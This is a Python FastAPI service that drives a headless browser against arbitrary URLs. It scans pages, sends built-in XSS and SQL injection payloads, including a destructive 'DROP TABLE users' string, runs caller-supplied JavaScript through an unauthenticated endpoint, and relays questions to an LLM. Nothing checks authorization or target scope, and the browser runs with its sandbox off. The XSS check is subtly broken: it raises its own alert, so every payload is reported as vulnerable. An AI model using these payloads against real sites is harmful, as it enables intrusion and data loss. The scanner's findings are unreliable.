import asyncio
import json
import os
import re
import base64
from datetime import datetime
from typing import Optional, List, Dict
from fastapi import FastAPI, HTTPException
from fastapi.responses import JSONResponse
from pydantic import BaseModel
from playwright.async_api import async_playwright, Browser, Page
from groq import Groq
import uvicorn

# ===== CONFIGURAÇÃO =====
GROQ_API_KEY = os.environ.get("GROQ_API_KEY", "")
PORT = int(os.environ.get("PORT", 8080))

# Inicializa Groq
groq_client = Groq(api_key=GROQ_API_KEY) if GROQ_API_KEY else None

# ===== MODELOS =====
class AskRequest(BaseModel):
    question: str

class ScanRequest(BaseModel):
    url: str

class TestXSSRequest(BaseModel):
    url: str

class TestSQLRequest(BaseModel):
    url: str

# ===== GERENCIADOR DE NAVEGADOR =====
class BrowserManager:
    def __init__(self):
        self.playwright = None
        self.browser = None
        self.page = None
        self.initialized = False
    
    async def init(self):
        """Inicializa o navegador"""
        if not self.initialized:
            self.playwright = await async_playwright().start()
            self.browser = await self.playwright.chromium.launch(
                headless=True,
                args=[
                    "--no-sandbox",
                    "--disable-dev-shm-usage",
                    "--disable-gpu",
                    "--disable-web-security",
                    "--disable-features=VizDisplayCompositor",
                    "--disable-setuid-sandbox"
                ]
            )
            self.page = await self.browser.new_page()
            self.initialized = True
        return self.page
    
    async def close(self):
        """Fecha o navegador"""
        if self.browser:
            await self.browser.close()
        if self.playwright:
            await self.playwright.stop()
        self.initialized = False
    
    async def new_page(self):
        """Cria uma nova página"""
        return await self.browser.new_page()

browser_manager = BrowserManager()

# ===== FASTAPI APP =====
app = FastAPI(title="Playwright Agent", description="Agente com navegador real")

# ===== ROTAS =====
@app.get("/")
async def root():
    return {
        "status": "online",
        "service": "Playwright Agent",
        "time": datetime.now().isoformat()
    }

@app.get("/ping")
async def ping():
    """Verifica se o servidor está online"""
    return {
        "status": "online",
        "time": datetime.now().isoformat(),
        "playwright_ready": browser_manager.initialized
    }

@app.post("/ask")
async def ask(request: AskRequest):
    """Pergunta para a IA"""
    if not groq_client:
        raise HTTPException(status_code=500, detail="GROQ_API_KEY não configurada")
    
    try:
        completion = groq_client.chat.completions.create(
            model="llama-3.3-70b-versatile",
            messages=[
                {"role": "system", "content": "Você é um assistente técnico especializado em segurança. Responda em português de forma clara e direta."},
                {"role": "user", "content": request.question}
            ],
            temperature=0.7,
            max_tokens=1000
        )
        
        return {"answer": completion.choices[0].message.content}
    except Exception as e:
        raise HTTPException(status_code=500, detail=str(e))

@app.post("/scan")
async def scan(request: ScanRequest):
    """Faz scan completo do site usando Playwright"""
    try:
        page = await browser_manager.init()
        
        # Navega para o site
        await page.goto(request.url, wait_until="networkidle", timeout=30000)
        
        # Pega informações
        title = await page.title()
        final_url = page.url
        html = await page.content()
        
        # Tira screenshot
        screenshot_bytes = await page.screenshot(full_page=True)
        screenshot_b64 = base64.b64encode(screenshot_bytes).decode()
        
        # Encontra formulários
        forms = await page.query_selector_all('form')
        forms_data = []
        for form in forms:
            action = await form.get_attribute('action')
            method = await form.get_attribute('method') or 'GET'
            inputs = await form.query_selector_all('input, textarea, select')
            forms_data.append({
                "action": action,
                "method": method,
                "inputs": len(inputs)
            })
        
        # Encontra links
        links = await page.query_selector_all('a[href]')
        links_data = []
        for link in links[:30]:
            href = await link.get_attribute('href')
            text = await link.inner_text()
            if href and href.startswith('http'):
                links_data.append({"url": href, "text": text[:50]})
        
        # Encontra scripts
        scripts = await page.query_selector_all('script[src]')
        scripts_data = []
        for script in scripts[:20]:
            src = await script.get_attribute('src')
            if src:
                scripts_data.append(src)
        
        # Headers da requisição (via evaluate)
        headers = await page.evaluate('''() => {
            const headers = {};
            document.querySelectorAll('meta[name]').forEach(meta => {
                headers[meta.getAttribute('name')] = meta.getAttribute('content');
            });
            return headers;
        }''')
        
        return {
            "success": True,
            "url": request.url,
            "final_url": final_url,
            "title": title,
            "html_length": len(html),
            "forms": forms_data,
            "links_count": len(links_data),
            "links": links_data[:20],
            "scripts": scripts_data,
            "headers": headers,
            "screenshot": screenshot_b64[:100] + "...",  # Preview
            "timestamp": datetime.now().isoformat()
        }
        
    except Exception as e:
        raise HTTPException(status_code=500, detail=str(e))

@app.post("/test-xss")
async def test_xss(request: TestXSSRequest):
    """Testa vulnerabilidade XSS usando Playwright"""
    try:
        page = await browser_manager.init()
        
        payloads = [
            "<script>alert('XSS')</script>",
            "<img src=x onerror=alert(1)>",
            "javascript:alert('XSS')",
            "<svg onload=alert(1)>",
            "<body onload=alert(1)>",
            "<ScRiPt>alert(1)</ScRiPt>"
        ]
        
        results = []
        
        for payload in payloads:
            try:
                test_url = f"{request.url}?q={payload}"
                await page.goto(test_url, timeout=10000)
                
                # Verifica se o payload foi refletido
                content = await page.content()
                dialog_detected = False
                
                # Verifica se houve alerta (via console)
                def on_dialog(dialog):
                    nonlocal dialog_detected
                    dialog_detected = True
                    dialog.dismiss()
                
                page.on('dialog', on_dialog)
                await page.evaluate(f"alert('test')")
                await asyncio.sleep(0.5)
                page.remove_listener('dialog', on_dialog)
                
                if payload in content or dialog_detected:
                    results.append({
                        "payload": payload,
                        "vulnerable": True,
                        "reflected": payload in content
                    })
            except:
                results.append({
                    "payload": payload,
                    "vulnerable": False,
                    "error": True
                })
        
        return {
            "success": True,
            "url": request.url,
            "tests": len(payloads),
            "vulnerabilities": [r for r in results if r.get("vulnerable")],
            "timestamp": datetime.now().isoformat()
        }
        
    except Exception as e:
        raise HTTPException(status_code=500, detail=str(e))

@app.post("/test-sql")
async def test_sql(request: TestSQLRequest):
    """Testa vulnerabilidade SQL Injection usando Playwright"""
    try:
        page = await browser_manager.init()
        
        payloads = [
            "' OR '1'='1",
            "1' UNION SELECT NULL--",
            "admin' --",
            "' AND 1=1--",
            "1; DROP TABLE users--",
            "1' OR '1' = '1"
        ]
        
        sql_errors = ["sql", "mysql", "syntax", "ora-", "postgres", "microsoft", "odbc"]
        results = []
        
        for payload in payloads:
            try:
                test_url = f"{request.url}?id={payload}"
                await page.goto(test_url, timeout=10000)
                content = await page.content()
                
                error_found = any(err in content.lower() for err in sql_errors)
                
                if error_found:
                    results.append({
                        "payload": payload,
                        "vulnerable": True,
                        "error_detected": True
                    })
            except:
                pass
        
        return {
            "success": True,
            "url": request.url,
            "tests": len(payloads),
            "vulnerabilities": results,
            "timestamp": datetime.now().isoformat()
        }
        
    except Exception as e:
        raise HTTPException(status_code=500, detail=str(e))

@app.post("/screenshot")
async def take_screenshot(request: ScanRequest):
    """Tira screenshot do site"""
    try:
        page = await browser_manager.init()
        
        await page.goto(request.url, wait_until="networkidle", timeout=30000)
        screenshot_bytes = await page.screenshot(full_page=True)
        screenshot_b64 = base64.b64encode(screenshot_bytes).decode()
        
        return {
            "success": True,
            "url": request.url,
            "screenshot": screenshot_b64,
            "timestamp": datetime.now().isoformat()
        }
        
    except Exception as e:
        raise HTTPException(status_code=500, detail=str(e))

@app.post("/get-html")
async def get_html(request: ScanRequest):
    """Pega o HTML completo do site"""
    try:
        page = await browser_manager.init()
        
        await page.goto(request.url, wait_until="networkidle", timeout=30000)
        html = await page.content()
        
        return {
            "success": True,
            "url": request.url,
            "html": html,
            "size": len(html),
            "timestamp": datetime.now().isoformat()
        }
        
    except Exception as e:
        raise HTTPException(status_code=500, detail=str(e))

@app.post("/execute-js")
async def execute_js(request: dict):
    """Executa JavaScript no contexto da página"""
    try:
        page = await browser_manager.init()
        url = request.get("url", "")
        script = request.get("script", "")
        
        await page.goto(url, wait_until="networkidle", timeout=30000)
        result = await page.evaluate(script)
        
        return {
            "success": True,
            "url": url,
            "result": str(result),
            "timestamp": datetime.now().isoformat()
        }
        
    except Exception as e:
        raise HTTPException(status_code=500, detail=str(e))

@app.on_event("startup")
async def startup():
    """Inicializa o navegador quando o servidor começa"""
    print("🚀 Iniciando Playwright...")
    await browser_manager.init()
    print("✅ Playwright pronto!")

@app.on_event("shutdown")
async def shutdown():
    """Fecha o navegador quando o servidor para"""
    print("🛑 Fechando Playwright...")
    await browser_manager.close()
    print("✅ Playwright fechado!")

# ===== MAIN =====
if __name__ == "__main__":
    print("""
    ╔══════════════════════════════════════════════════════════════════╗
    ║           🤖 PLAYWRIGHT AGENT - NAVEGADOR REAL 🤖                 ║
    ║                                                                   ║
    ║  ✅ Scan completo de sites                                       ║
    ║  ✅ Teste XSS e SQL Injection                                    ║
    ║  ✅ Screenshot de páginas                                        ║
    ║  ✅ Execução de JavaScript                                       ║
    ║  ✅ IA Groq integrada                                            ║
    ╚══════════════════════════════════════════════════════════════════╝
    """)
    
    uvicorn.run(app, host="0.0.0.0", port=PORT)
